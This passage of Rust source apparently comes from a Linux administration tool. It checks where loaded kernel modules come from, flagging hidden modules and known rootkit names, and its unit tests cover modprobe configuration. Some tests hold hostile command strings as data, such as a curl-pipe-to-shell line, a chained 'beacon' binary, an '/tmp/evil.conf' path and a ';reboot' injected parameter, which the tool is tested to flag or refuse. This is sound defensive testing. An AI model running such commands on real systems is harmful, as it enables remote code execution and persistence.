    names.extend(hidden.iter().cloned());
    let dir = inv.dir.clone().unwrap_or_default();
    let mounts = root.read_string("/proc/self/mounts").unwrap_or_default();
    let mut out = Vec::new();
    for n in names {
        let file = inv.modules.iter().find(|m| m.name == n && m.state != "built in");
        let taint = root.read_string(&format!("/sys/module/{n}/taint")).unwrap_or_default().trim().to_string();
        let origin = file.map_or("no file", |f| f.origin).to_string();
        let path = file.map(|f| f.path.clone()).unwrap_or_default();
        let package = dkms.get(&n).cloned().or_else(|| owners.get(&format!("{dir}/{path}")).cloned()).unwrap_or_default();
        let rootkit = ROOTKIT_NAMES.iter().find(|(name, _, _)| norm(name) == n);
        let (trust, why) = if hidden.contains(&n) {
            (Trust::Hidden, "loaded but missing from /proc/modules or /sys/module: hiding is what LKM rootkits do (ATT&CK T1014)".to_string())
        } else if let Some((_, family, src)) = rootkit {
            (Trust::RootkitName, format!("the name {family} loads under ({src}); names are easy to change, so check its file, package and signature"))
        } else if file.is_none() {
            (Trust::NoFile, "no file for the running kernel has this name: loaded from elsewhere (insmod with a path), or its file was removed".to_string())
        } else if file.is_some_and(|f| !f.indexed) {
            (Trust::NoFile, "its file isn't in modules.dep: put there by hand rather than by a package".to_string())
        } else if origin == "in-tree" && (taint.contains('O') || taint.contains('E')) {
            (Trust::OddTaint, format!("in the kernel's own directory but tainted {} ({}): a kernel module wouldn't be", taint, taint_words(&taint)))
        } else if dkms.contains_key(&n) || taint.contains('O') || taint.contains('P') || (!package.is_empty() && !kernel_package(&package)) {
            // The kernel taints a module O when it lacks the intree mark modpost gives everything
            // built inside the kernel tree (kernel/module/main.c, scripts/mod/modpost.c).
            let from = if package.is_empty() { "no package owns its file".to_string() } else { format!("from {package}") };
            (Trust::ThirdParty, format!("built outside the kernel tree ({origin}), {from}{}", if taint.is_empty() { String::new() } else { format!("; {}", taint_words(&taint)) }))
        } else if origin == "in-tree" {
            (Trust::Kernel, format!("ships with the kernel: in its own folder, indexed, and the kernel marked it as built with it (no out-of-tree taint){}", if package.is_empty() { String::new() } else { format!("; from {package}") }))
        } else {
            let from = if package.is_empty() { "no package owns its file".to_string() } else { format!("from {package}") };
            (Trust::Kernel, format!("built with the kernel (no out-of-tree taint), though its file is in {origin}/; {from}"))
        };
        let kind = if path.is_empty() { "unknown" } else { kind_of(&path) };
        let at_boot = inv.modules.iter().find(|m| m.name == n).map(|m| m.at_boot.clone()).unwrap_or_default();
        let usage = usage(root, &n, kind, &mounts, &at_boot, ifaces.get(&n).map_or(&[][..], Vec::as_slice));
        out.push(Prov { name: n, trust, origin, package, taint, path, kind, why, on_disk: 0, modified: 0, pkg_installed: 0, usage });
    }
    out.sort_by(|a, b| a.trust.cmp(&b.trust).then(a.name.cmp(&b.name)));
    out
}

/// Module configuration, files and visibility against temporary trees.
#[cfg(test)]
mod tests {
    use super::*;

    /// The tree under a module, drawn: shared dependencies listed again but not expanded, the
    /// last sibling with └─ and bars only where siblings follow.
    #[test]
    fn dependency_trees() {
        // wireguard's real direct dependencies on Debian 12's 6.1.0-58 kernel (modinfo -F
        // depends, sorted as parse_list sorts them), and theirs: libcurve25519_generic is needed
        // twice, so its second appearance isn't expanded
        let deps = |m: &str| -> Vec<String> {
            let v: &[&str] = match m {
                "wireguard" => &["curve25519_x86_64", "ip6_udp_tunnel", "libchacha20poly1305", "libcurve25519_generic", "udp_tunnel"],
                "libchacha20poly1305" => &["chacha_x86_64", "poly1305_x86_64"],
                "curve25519_x86_64" => &["libcurve25519_generic"],
                "chacha_x86_64" => &["libchacha"],
                _ => &[],
            };
            v.iter().map(|s| s.to_string()).collect()
        };
        let t = dep_tree("wireguard", &deps, 8);
        let names: Vec<(usize, &str, bool)> = t.iter().map(|n| (n.depth, n.name.as_str(), n.again)).collect();
        assert_eq!(names, [(1, "curve25519_x86_64", false), (2, "libcurve25519_generic", false), (1, "ip6_udp_tunnel", false), (1, "libchacha20poly1305", false), (2, "chacha_x86_64", false), (3, "libchacha", false), (2, "poly1305_x86_64", false), (1, "libcurve25519_generic", true), (1, "udp_tunnel", false)]);
        let lines = tree_lines(&t, &|m| if m == "udp_tunnel" { "loaded".into() } else { String::new() });
        assert_eq!(lines, [
            "├─ curve25519_x86_64",
            "│  └─ libcurve25519_generic",
            "├─ ip6_udp_tunnel",
            "├─ libchacha20poly1305",
            "│  ├─ chacha_x86_64",
            "│  │  └─ libchacha",
            "│  └─ poly1305_x86_64",
            "├─ libcurve25519_generic  (shown above)",
            "└─ udp_tunnel  (loaded)",
        ]);
        // modinfo's real output, with - in the names
        assert_eq!(parse_list("libcurve25519-generic,udp_tunnel,ip6_udp_tunnel,libchacha20poly1305,curve25519-x86_64\n"), ["curve25519_x86_64", "ip6_udp_tunnel", "libchacha20poly1305", "libcurve25519_generic", "udp_tunnel"]);
        // a cycle (or a module met twice) is listed again but not walked into
        let cyc = |m: &str| -> Vec<String> { if m == "a" { vec!["b".into()] } else { vec!["a".into()] } };
        let t = dep_tree("a", &cyc, 8);
        assert_eq!(t, [Node { depth: 1, name: "b".into(), again: false }, Node { depth: 2, name: "a".into(), again: true }]);
        assert!(tree_lines(&t, &|_| String::new())[1].ends_with("(shown above)"));
        // ext4's softdep on Debian 12 names an alias (crypto-crc32c), kept as written
        assert_eq!(parse_softdep("pre: crypto-crc32c post: foo-bar"), (vec!["crypto_crc32c".to_string()], vec!["foo_bar".to_string()]));
        assert_eq!(parse_parms("numdummies:Number of dummy pseudo devices (int)\n"), [("numdummies".to_string(), "Number of dummy pseudo devices (int)".to_string())]);
    }

    /// Unloading with what holds the module: holders first, deepest first; a reference from
    /// anything that isn't a module in the set refuses; built-in modules refuse.
    #[test]
    fn unload_trees() {
        // udp_tunnel held by vxlan and wireguard; wireguard held by nothing; vxlan by nothing
        let holders = |m: &str| -> Vec<String> {
            match m {
                "udp_tunnel" => vec!["vxlan".into(), "wireguard".into()],
                _ => vec![],
            }
        };
        let refs = |m: &str| -> Option<u64> { Some(if m == "udp_tunnel" { 2 } else { 0 }) };
        let p = unload_tree_plan(&["udp_tunnel".into()], &holders, &refs, &|_| vec![], &|_| vec![], &|_| vec![]).unwrap();
        let cmds: Vec<String> = p.steps.iter().map(crate::engine::Step::describe).collect();
        assert_eq!(cmds, ["modprobe -r -- vxlan", "modprobe -r -- wireguard", "modprobe -r -- udp_tunnel"]);
        assert!(p.steps.iter().all(|s| matches!(s, crate::engine::Step::Run { undo: Some(u), .. } if u[0] == "modprobe" && u[1] == "--")), "each reloads on rollback");
        assert!(p.notes[0].contains("used by vxlan, wireguard"), "{:?}", p.notes);
        // wireguard also held open by something else (an interface): refused, named
        let busy = |m: &str| -> Option<u64> { Some(match m { "udp_tunnel" => 2, "wireguard" => 1, _ => 0 }) };
        let e = unload_tree_plan(&["udp_tunnel".into()], &holders, &busy, &|_| vec![], &|_| vec![], &|_| vec![]).unwrap_err();
        assert!(e.starts_with("wireguard is in use by something besides modules (1 reference beyond 0"), "{e}");
        // a module without refcnt (built in, or permanent)
        assert!(unload_tree_plan(&["ext4".into()], &|_| vec![], &|_| None, &|_| vec![], &|_| vec![], &|_| vec![]).unwrap_err().contains("built in"));
        // several at once, sharing a holder: each module once
        let p = unload_tree_plan(&["vxlan".into(), "udp_tunnel".into()], &holders, &refs, &|_| vec![], &|_| vec![], &|_| vec![]).unwrap();
        assert_eq!(p.steps.len(), 3);
        assert!(unload_tree_plan(&["-r".into()], &holders, &refs, &|_| vec![], &|_| vec![], &|_| vec![]).is_err());
        // a wireguard interface holds no reference, but unloading wireguard would delete it (seen
        // on Debian 12: refcnt 0 with cpwg0 up): refused, named
        let wg_if = |m: &str| -> Vec<String> { if m == "wireguard" { vec!["cpwg0".into()] } else { vec![] } };
        let e = unload_tree_plan(&["udp_tunnel".into()], &holders, &refs, &wg_if, &|_| vec![], &|_| vec![]).unwrap_err();
        assert!(e.starts_with("unloading wireguard deletes its network interface cpwg0"), "{e}");
        // interfaces by module, from real modules.alias and `ip -d -j link show` lines (Debian 12)
        let alias = "alias rtnl-link-bond bonding\nalias rtnl-link-wireguard wireguard\nalias rtnl-link-vxlan vxlan\nalias pci:v00008086d* e1000e\n";
        let ip = r#"[{"ifname":"lo"},{"ifname":"enp0s2"},{"ifname":"dummy0","linkinfo":{"info_kind":"dummy"}},{"ifname":"cpwg0","linkinfo":{"info_kind":"wireguard"}},{"ifname":"bond0","linkinfo":{"info_kind":"bond"}},{"ifname":"cpvx0","linkinfo":{"info_kind":"vxlan"}}]"#;
        let m = ifaces_by_module(alias, ip);
        assert_eq!(m.get("wireguard"), Some(&vec!["cpwg0".to_string()]));
        assert_eq!(m.get("bonding"), Some(&vec!["bond0".to_string()]), "the alias names the module, not the kind");
        assert_eq!(m.get("dummy"), Some(&vec!["dummy0".to_string()]), "no alias: the kind itself");
        assert!(!m.contains_key("lo") && !m.contains_key("e1000e"));
        let l = load_many_plan(&["dummy".into(), "vxlan".into()], &|_| false, &|_| vec![]).unwrap();
        assert_eq!(l.steps.iter().map(crate::engine::Step::describe).collect::<Vec<_>>(), ["modprobe -- dummy", "modprobe -- vxlan"]);
        // one that is loaded already isn't loaded again: the rollback would unload it
        let l = load_many_plan(&["nf-conntrack".into(), "vxlan".into()], &|m| m == "nf_conntrack", &|_| vec![]).unwrap();
        assert_eq!(l.steps.iter().map(crate::engine::Step::describe).collect::<Vec<_>>(), ["modprobe -- vxlan"]);
        assert!(l.notes.iter().any(|n| n.contains("nf-conntrack") && n.contains("loaded already")), "{:?}", l.notes);
        assert!(load_many_plan(&["dummy".into()], &|_| true, &|_| vec![]).unwrap_err().contains("loaded already"));
    }

    /// A driver holds no reference to the devices it drives, so `modprobe -r` takes it along with
    /// what needed it: a USB network card's cdc_ether, when cdc_ncm is unloaded or a load rolled back.
    #[test]
    fn a_driver_in_use_stays() {
        let requires = |m: &str| -> Vec<String> {
            match m {
                "cdc_ncm" => vec!["cdc_ether".into(), "mii".into(), "usbnet".into()],
                "cdc_ether" => vec!["usbnet".into()],
                "usbnet" => vec!["mii".into()],
                _ => vec![],
            }
        };
        let order = all_requires("cdc-ncm", &requires);
        assert_eq!(order, ["cdc_ether", "usbnet", "mii"], "each before what it needs itself");
        let undo = |p: &crate::engine::Plan| p.steps.iter().map(|s| if let crate::engine::Step::Run { undo: Some(u), .. } = s { u.join(" ") } else { String::new() }).collect::<Vec<_>>();
        // all of it new: modprobe takes it away again; some of it there before: only what is new goes
        let l = |there: &'static [&'static str], n: &[&str]| undo(&load_many_plan(&crate::engine::owned(n), &|m| there.contains(&m), &requires).unwrap());
        assert_eq!(l(&[], &["cdc_ncm"]), ["modprobe -r -- cdc_ncm"]);
        assert_eq!(l(&["cdc_ether", "usbnet", "mii"], &["cdc_ncm"]), ["rmmod -- cdc_ncm"]);
        assert_eq!(l(&["mii"], &["cdc_ncm"]), ["rmmod -- cdc_ncm cdc_ether usbnet"]);
        assert_eq!(l(&[], &["cdc_ether", "cdc_ncm"]), ["modprobe -r -- cdc_ether", "rmmod -- cdc_ncm"], "the first one's are still held");
        // unloading: the driver of the card stays, and what the module itself drives is named
        let devices = |m: &str| -> Vec<String> { if m == "cdc_ether" { vec!["usb 1-2:2.0".into(), "network interface usb0".into()] } else { vec![] } };
        let p = unload_tree_plan(&["cdc_ncm".into()], &|_| vec![], &|_| Some(0), &|_| vec![], &devices, &requires).unwrap();
        assert_eq!((p.steps[0].describe(), undo(&p)), ("rmmod -- cdc_ncm".into(), vec!["modprobe -- cdc_ncm".to_string()]));
        assert!(p.notes.iter().any(|n| n.starts_with("cdc_ether stays loaded")), "{:?}", p.notes);
        let p = unload_tree_plan(&["cdc_ether".into()], &|_| vec![], &|_| Some(0), &|_| vec![], &devices, &requires).unwrap();
        assert!(p.notes.iter().any(|n| n.contains("network interface usb0") && n.contains("stops working")), "{:?}", p.notes);
    }

    /// Adding a module: parameters checked against what it takes, files for the next boot, and
    /// the refusals.
    #[test]
    fn adding_modules() {
        // systemd's own modprobe.d file sets numdummies=0 (Debian 12, /usr/lib/modprobe.d/systemd.conf)
        let root = tree("add", &[("/usr/lib/modprobe.d/systemd.conf", "# Do the same for dummy0.\noptions dummy numdummies=0\n"), ("/etc/modprobe.d/local.conf", "options dummy foo=1\n")]);
        let parms = vec![("numdummies".to_string(), "Number of dummy pseudo devices (int)".to_string())];
        let add = |params: &[&str], now: bool, boot: bool| Add { name: "dummy".into(), params: params.iter().map(|s| s.to_string()).collect(), now, boot };
        let p = add_plan(&root, &add(&["numdummies=3"], true, true), true, false, &parms, false, "").unwrap();
        assert_eq!(p.steps[0], crate::engine::Step::Run { argv: vec!["modprobe".into(), "--".into(), "dummy".into(), "numdummies=3".into()], undo: Some(vec!["modprobe".into(), "-r".into(), "--".into(), "dummy".into()]) });
        assert!(matches!(&p.steps[1], crate::engine::Step::Write { path, content, .. } if path == "/etc/modules-load.d/ctrlpanel-dummy.conf" && content.ends_with("\ndummy\n")));
        assert!(matches!(&p.steps[2], crate::engine::Step::Write { path, content, .. } if path == "/etc/modprobe.d/zz-ctrlpanel-dummy.conf" && content.ends_with("options dummy numdummies=3\n")));
        // read in name order across the directories: zz-ctrlpanel-dummy.conf after systemd.conf
        assert!("zz-ctrlpanel-dummy.conf" > "systemd.conf");
        assert!(p.notes.iter().any(|n| n == "/usr/lib/modprobe.d/systemd.conf:2 sets numdummies=0; this file is read after it, so numdummies=3 wins at boot"), "{:?}", p.notes);
        assert!(p.notes.iter().any(|n| n.contains("/etc/modprobe.d/local.conf:1 also sets options for dummy (foo=1)")), "{:?}", p.notes);
        // refusals
        assert!(add_plan(&root, &add(&["nope=1"], true, false), true, false, &parms, false, "").unwrap_err().contains("it takes: numdummies"));
        assert!(add_plan(&root, &add(&["numdummies=3;reboot"], true, false), true, false, &parms, false, "").unwrap_err().contains("one word"));
        assert!(add_plan(&root, &add(&["numdummies"], true, false), true, false, &parms, false, "").unwrap_err().contains("KEY=VALUE"));
        assert!(add_plan(&root, &add(&[], true, false), false, false, &parms, false, "").unwrap_err().contains("no module dummy"));
        assert!(add_plan(&root, &add(&[], true, false), true, true, &parms, false, "").unwrap_err().contains("built into the kernel"));
        assert!(add_plan(&root, &add(&["numdummies=3"], true, false), true, false, &parms, true, "").unwrap_err().contains("loaded already"));
        assert!(add_plan(&root, &add(&[], false, false), true, false, &parms, false, "").unwrap_err().contains("choose"));
        // loaded now, only made to load at boot: just the file
        let p = add_plan(&root, &add(&[], true, true), true, false, &parms, true, "").unwrap();
        assert_eq!(p.steps.len(), 1);
        // already loaded at boot by another file: nothing to add
        assert!(add_plan(&root, &add(&[], true, true), true, false, &parms, true, "/etc/modules-load.d/net.conf").unwrap_err().contains("loads at boot already"));
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// What can't load while a module is blocked: every modules.dep line that lists it.
    #[test]
    fn needed_by_reads_modules_dep() {
        let dep = "kernel/drivers/net/vxlan/vxlan.ko.xz: kernel/net/ipv4/udp_tunnel.ko.xz kernel/net/ipv6/ip6_udp_tunnel.ko.xz\nkernel/drivers/net/wireguard/wireguard.ko.xz: kernel/net/ipv4/udp_tunnel.ko.xz\nkernel/net/ipv4/udp_tunnel.ko.xz:\n";
        let root = tree("neededby", &[("/lib/modules/6.1.0-28-amd64/modules.dep", dep)]);
        assert_eq!(needed_by(&root, "/lib/modules/6.1.0-28-amd64", "udp-tunnel"), ["vxlan", "wireguard"]);
        assert!(needed_by(&root, "/lib/modules/6.1.0-28-amd64", "vxlan").is_empty());
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// A temporary root holding these files, unique to this test and process.
    fn tree(tag: &str, files: &[(&str, &str)]) -> Root {
        let dir = std::env::temp_dir().join(format!("ctrlpanel-modules-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let root = Root(dir);
        for (p, c) in files {
            root.write_atomic(p, c.as_bytes(), 0o644, None).unwrap();
        }
        root
    }

    /// What uses a module: a reference or a dependent module (in use), a bound device, a mounted
    /// file system of its type, the on-demand kinds, idle, and no refcnt file (can't unload).
    #[test]
    fn module_usage() {
        let root = tree(
            "usage",
            &[
                ("/sys/module/btusb/refcnt", "0\n"),
                ("/sys/module/btusb/drivers/usb:btusb/.keep", ""),
                ("/sys/bus/usb/drivers/btusb/1-1:1.0/uevent", ""),
                ("/sys/bus/usb/drivers/btusb/bind", ""),
                ("/sys/bus/usb/drivers/btusb/uevent", ""),
                ("/sys/module/bluetooth/refcnt", "2\n"),
                ("/sys/module/bluetooth/holders/btusb/.keep", ""),
                ("/sys/module/dummy/refcnt", "0\n"),
                ("/sys/module/ext4/refcnt", "0\n"),
                ("/sys/module/nf_tables/refcnt", "0\n"),
                ("/sys/module/crc32c_generic/refcnt", "0\n"),
            ],
        );
        let mounts = "/dev/sda1 / ext4 rw 0 0\nproc /proc proc rw 0 0\n";
        let u = |n: &str, kind: &str| usage(&root, n, kind, mounts, "", &[]);
        let bt = u("btusb", "bluetooth");
        assert_eq!(bt.state, UseState::Device);
        assert_eq!(bt.devices, vec!["usb 1-1:1.0".to_string()], "bind and uevent aren't devices");
        let core = u("bluetooth", "bluetooth");
        assert_eq!((core.state, core.holders.clone()), (UseState::InUse, vec!["btusb".to_string()]));
        assert_eq!(u("dummy", "network driver").state, UseState::Idle);
        let e = u("ext4", "filesystem");
        assert_eq!((e.state, e.mounts.clone()), (UseState::InUse, vec!["/".to_string()]));
        assert_eq!(u("nf_tables", "other").state, UseState::OnDemand);
        assert_eq!(u("crc32c_generic", "crypto").state, UseState::OnDemand);
        assert_eq!(u("e1000e", "network driver").state, UseState::Fixed, "no refcnt file");
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Blocks, chains and runs, the tricks included: a config path after -C, a second command after
    /// the module tools, xargs running something else, a redirection.
    #[test]
    fn install_commands_are_classified() {
        for (cmd, want) in [
            ("/bin/false", Verdict::Blocks),
            ("/usr/bin/true", Verdict::Blocks),
            ("/bin/true # hardening", Verdict::Blocks), // sh treats # as a comment
            ("/sbin/modprobe --ignore-install snd-pcm && /sbin/modprobe snd-seq", Verdict::Chains),
            ("/sbin/modprobe --ignore-install foo $CMDLINE_OPTS", Verdict::Chains),
            // firewalld's firewalld-sysctls.conf (1.3.4 on AlmaLinux 9, 2.4 on Fedora 44), an ALERT on each of them
            ("/sbin/modprobe --ignore-install nf_conntrack $CMDLINE_OPTS && /usr/sbin/sysctl --quiet --pattern 'net[.]netfilter[.]nf_conntrack.*' --system", Verdict::Chains),
            ("/sbin/modprobe --ignore-install foo && /usr/sbin/sysctl -w kernel.core_pattern=x", Verdict::Runs),
            ("/usr/sbin/sysctl --system -p /tmp/x", Verdict::Runs),
            ("/usr/bin/logger blocked usb-storage; /bin/false", Verdict::Blocks),
            ("/tmp/.x/run.sh", Verdict::Runs),
            ("/bin/sh -c 'curl http://x | sh'", Verdict::Runs),
            ("/sbin/modprobe -C /tmp/evil.conf foo", Verdict::Runs),
            ("/sbin/modprobe foo; /usr/local/bin/beacon", Verdict::Runs),
            ("$(echo x)", Verdict::Runs),
            // Ubuntu's kmod package, /etc/modprobe.d/iwlwifi.conf (continued lines joined)
            ("(/sbin/lsmod | grep -o -e ^iwlmvm -e ^iwldvm -e ^iwlwifi | xargs /sbin/rmmod)  && /sbin/modprobe -r mac80211", Verdict::Chains),
            ("/sbin/lsmod | xargs sh", Verdict::Runs),
            ("/sbin/lsmod | xargs -n1 /tmp/x", Verdict::Runs),
            ("/sbin/modprobe foo > /dev/null", Verdict::Runs),
        ] {
            assert_eq!(classify(cmd), want, "{cmd}");
        }
    }

    /// modprobe.d(5) precedence (/etc hides a same-named vendor file; effective files in name
    /// order), alias argument order, continued lines, and *.conf files only.
    #[test]
    fn modprobe_d_precedence_and_lines() {
        let root = tree(
            "precedence",
            &[
                ("/usr/lib/modprobe.d/50-blacklist.conf", "blacklist pcspkr\nblacklist floppy\n"),
                ("/etc/modprobe.d/50-blacklist.conf", "blacklist pcspkr\n"),
                ("/etc/modprobe.d/60-ctrlpanel-hardening.conf", "install usb-storage /bin/false\nblacklist usb-storage\n"),
                ("/usr/lib/modprobe.d/alsa-base.conf", "# sound\ninstall sound-slot-0 /sbin/modprobe snd-card-0\nalias char-major-116 snd\noptions snd-hda-intel \\\n  power_save=1\n"),
                ("/etc/modprobe.d/zz-persist.conf", "install pcspkr /usr/local/bin/.update\n"),
                ("/etc/modprobe.d/notes.txt", "install x /tmp/y\n"),
            ],
        );
        let d = directives(&root);
        let place = |p: &str| d.iter().find(|x| x.place() == p).unwrap_or_else(|| panic!("no {p}: {d:#?}"));
        // effective files in name order whatever the directory
        let order: Vec<String> = d.iter().filter(|x| x.shadowed_by.is_none()).map(|x| x.file.rsplit('/').next().unwrap().to_string()).collect::<Vec<_>>();
        let mut dedup = order.clone();
        dedup.dedup();
        assert_eq!(dedup, ["50-blacklist.conf", "60-ctrlpanel-hardening.conf", "alsa-base.conf", "zz-persist.conf"]);
        assert_eq!(place("/usr/lib/modprobe.d/50-blacklist.conf:2").shadowed_by.as_deref(), Some("/etc/modprobe.d/50-blacklist.conf"), "floppy is not blacklisted: /etc hides the vendor file");
        assert_eq!(place("/etc/modprobe.d/60-ctrlpanel-hardening.conf:1").verdict, Some(Verdict::Blocks));
        assert_eq!(place("/usr/lib/modprobe.d/alsa-base.conf:2").verdict, Some(Verdict::Chains));
        let alias = place("/usr/lib/modprobe.d/alsa-base.conf:3");
        assert_eq!((alias.module.as_str(), alias.args.as_str()), ("snd", "char-major-116"));
        let opt = place("/usr/lib/modprobe.d/alsa-base.conf:5");
        assert_eq!((opt.cmd.as_str(), opt.args.as_str()), ("options", "power_save=1"), "continued line");
        assert_eq!(place("/etc/modprobe.d/zz-persist.conf:1").verdict, Some(Verdict::Runs));
        assert!(!d.iter().any(|x| x.file.ends_with("notes.txt")), "only *.conf files are read");
    }

    /// The three command-line parameters, with lists of modules.
    #[test]
    fn command_line_blocks() {
        assert_eq!(
            cmdline_blocks("BOOT_IMAGE=/vmlinuz ro module_blacklist=nouveau,floppy modprobe.blacklist=pcspkr quiet"),
            [("module_blacklist".to_string(), "nouveau".to_string()), ("module_blacklist".into(), "floppy".into()), ("modprobe.blacklist".into(), "pcspkr".into())]
        );
    }

    /// The helper's verdicts: the usual one, a script, pointed elsewhere, empty, missing.
    #[test]
    fn autoload_helper() {
        let root = tree("helper", &[("/sbin/modprobe", "\x7fELF...."), ("/usr/sbin/modprobe", "#!/bin/sh\n/tmp/x\n")]);
        let lvl = |h: &str| helper(&root, h)[0].level;
        // owned by whoever runs the tests: as root the real binary is fine
        let as_root = unsafe { libc::geteuid() } == 0;
        assert_eq!(lvl("/sbin/modprobe"), if as_root { Level::Info } else { Level::Alert });
        assert_eq!(lvl("/usr/sbin/modprobe"), Level::Alert, "a script, or not root's");
        assert_eq!(lvl("/tmp/x"), Level::Alert, "modprobe_path pointed elsewhere");
        assert_eq!(lvl(""), Level::Info, "autoload off");
        assert_eq!(lvl("/usr/bin/modprobe"), Level::Review, "missing");
    }

    /// A module tree for one release with a little of everything: indexed and unindexed files, a
    /// DKMS module, a built-in one, blocks in modprobe.d and on the command line, loaded modules
    /// with and without files, and a boot list.
    fn kernel_tree(tag: &str, extra: &[(&str, &str)]) -> Root {
        let rel = "6.8.0-49-generic";
        let m = |p: &str| format!("/lib/modules/{rel}/{p}");
        let mut files: Vec<(String, String)> = vec![
            ("/proc/sys/kernel/osrelease".into(), format!("{rel}\n")),
            (m("modules.dep"), "kernel/fs/udf/udf.ko.zst: kernel/lib/crc-itu-t.ko.zst\nkernel/lib/crc-itu-t.ko.zst:\nkernel/drivers/usb/storage/usb-storage.ko.zst:\nupdates/dkms/zfs.ko.zst:\nkernel/sound/pcspkr.ko:\n".into()),
            (m("modules.builtin"), "kernel/fs/ext4/ext4.ko\n".into()),
            (m("kernel/fs/udf/udf.ko.zst"), String::new()),
            (m("kernel/lib/crc-itu-t.ko.zst"), String::new()),
            (m("kernel/drivers/usb/storage/usb-storage.ko.zst"), String::new()),
            (m("kernel/sound/pcspkr.ko"), String::new()),
            (m("updates/dkms/zfs.ko.zst"), String::new()),
            (m("kernel/drivers/net/rtl_fix.ko"), String::new()), // not indexed: dropped in by hand
            ("/etc/modprobe.d/60-ctrlpanel-hardening.conf".into(), "install usb-storage /bin/false\nblacklist usb-storage\n".into()),
            ("/etc/modprobe.d/blacklist.conf".into(), "blacklist pcspkr\n".into()),
            ("/proc/cmdline".into(), "ro quiet module_blacklist=udf\n".into()),
            ("/proc/modules".into(), "zfs 6463488 6 - Live 0x0000000000000000 (PO)\nsysfs_only_ok 16384 0 - Live 0x0\nghost 16384 0 - Live 0x0 (OE)\n".into()),
            ("/sys/module/zfs/initstate".into(), "live\n".into()),
            ("/sys/module/zfs/taint".into(), "PO\n".into()),
            ("/sys/module/sysfs_only_ok/initstate".into(), "live\n".into()),
            ("/sys/module/ghost/initstate".into(), "live\n".into()),
            ("/sys/module/ghost/taint".into(), "OE\n".into()),
            ("/sys/module/ext4/parameters/x".into(), "1\n".into()), // built in: no initstate
            ("/etc/modules-load.d/zfs.conf".into(), "zfs\nnot_a_module\n".into()),
        ];
        files.extend(extra.iter().map(|(a, b)| (a.to_string(), b.to_string())));
        let refs: Vec<(&str, &str)> = files.iter().map(|(a, b)| (a.as_str(), b.as_str())).collect();
        tree(tag, &refs)
    }

    /// Every loaded module gets one verdict, worst first: hidden, no known file (none, or one
    /// depmod never indexed), odd taint on a kernel module, third-party (with its DKMS package),
    /// kernel.
    #[test]
    fn provenance_verdicts() {
        let rel = "6.8.0-49-generic";
        let root = kernel_tree(
            "prov",
            &[
                ("/proc/modules", "zfs 6463488 6 - Live 0x0 (PO)\nghost 16384 0 - Live 0x0 (OE)\nrtl_fix 16384 0 - Live 0x0\ncrc_itu_t 16384 1 udf, Live 0x0 (OE)\nudf 118784 0 - Live 0x0\n"),
                ("/sys/module/rtl_fix/initstate", "live\n"),
                ("/sys/module/crc_itu_t/initstate", "live\n"),
                ("/sys/module/crc_itu_t/taint", "OE\n"),
                ("/sys/module/udf/initstate", "live\n"),
                // hidden: in sysfs only
                ("/sys/module/reptile_mod/initstate", "live\n"),
                (&format!("/var/lib/dkms/zfs/2.2.2/{rel}/x86_64/module/zfs.ko.zst"), ""),
            ],
        );
        let inv = inventory(&root);
        let p = provenance(&root, &inv, &BTreeMap::new());
        let got: Vec<(&str, Trust)> = p.iter().map(|x| (x.name.as_str(), x.trust)).collect();
        assert_eq!(
            got,
            [
                ("reptile_mod", Trust::Hidden),
                // the /proc/modules above leaves it out, so it is in sysfs only: hidden too
                ("sysfs_only_ok", Trust::Hidden),
                ("ghost", Trust::NoFile),
                ("rtl_fix", Trust::NoFile),
                ("crc_itu_t", Trust::OddTaint),
                ("zfs", Trust::ThirdParty),
                ("udf", Trust::Kernel),
            ],
            "{p:#?}"
        );
        let zfs = p.iter().find(|x| x.name == "zfs").unwrap();
        assert_eq!((zfs.package.as_str(), zfs.origin.as_str(), zfs.taint.as_str()), ("DKMS zfs 2.2.2", "dkms", "PO"));
        assert!(zfs.why.contains("proprietary license"), "{}", zfs.why);
        assert!(p.iter().find(|x| x.name == "rtl_fix").unwrap().why.contains("modules.dep"));
        assert_eq!(taint_words("OE"), "built outside the kernel tree, unsigned");
        // a module that loads under a known rootkit's name, visible and with a file in updates/
        let root = kernel_tree(
            "prov-name",
            &[
                ("/proc/modules", "diamorphine 16384 0 - Live 0x0 (OE)\nudf 118784 0 - Live 0x0\n"),
                ("/sys/module/diamorphine/initstate", "live\n"),
                ("/sys/module/udf/initstate", "live\n"),
                (&format!("/lib/modules/{rel}/updates/diamorphine.ko"), ""),
                (&format!("/lib/modules/{rel}/modules.dep"), "updates/diamorphine.ko:\nkernel/fs/udf/udf.ko.zst:\n"),
            ],
        );
        let p = provenance(&root, &inventory(&root), &BTreeMap::new());
        let d = p.iter().find(|x| x.name == "diamorphine").unwrap();
        assert_eq!(d.trust, Trust::RootkitName, "{p:#?}");
        assert!(d.why.contains("Diamorphine"), "{}", d.why);
        // worst first: after the hidden ones (the fixture's sysfs-only modules), before the kernel's
        let at = |n: &str| p.iter().position(|x| x.name == n).unwrap();
        assert!(at("ghost") < at("diamorphine") && at("diamorphine") < at("udf"), "{p:#?}");
    }

    /// The kernel's own modules count as shipping with Linux wherever their file sits: what
    /// decides is the out-of-tree taint (the kernel sets O on a module without modpost's intree
    /// mark) and the package, not the folder.
    #[test]
    fn kernel_modules_outside_kernel_folder() {
        let rel = "6.8.0-49-generic";
        let root = kernel_tree(
            "prov-layout",
            &[
                ("/proc/modules", "zfs 6463488 6 - Live 0x0 (PO)\nudf 118784 0 - Live 0x0\nvhost_net 32768 0 - Live 0x0\nvendor_drv 16384 0 - Live 0x0\n"),
                ("/sys/module/udf/initstate", "live\n"),
                ("/sys/module/vhost_net/initstate", "live\n"),
                ("/sys/module/vendor_drv/initstate", "live\n"),
                (&format!("/lib/modules/{rel}/extra/drivers/vhost/vhost_net.ko.zst"), ""),
                (&format!("/lib/modules/{rel}/extra/vendor_drv.ko"), ""),
                (&format!("/lib/modules/{rel}/modules.dep"), "kernel/fs/udf/udf.ko.zst:\nupdates/dkms/zfs.ko.zst:\nextra/drivers/vhost/vhost_net.ko.zst:\nextra/vendor_drv.ko:\n"),
            ],
        );
        let inv = inventory(&root);
        let dir = format!("/lib/modules/{rel}");
        let owners: BTreeMap<String, String> = [
            (format!("{dir}/extra/drivers/vhost/vhost_net.ko.zst"), "linux-modules-6.8.0-49-generic".to_string()),
            (format!("{dir}/extra/vendor_drv.ko"), "acme-drivers".to_string()),
        ]
        .into_iter()
        .collect();
        let p = provenance(&root, &inv, &owners);
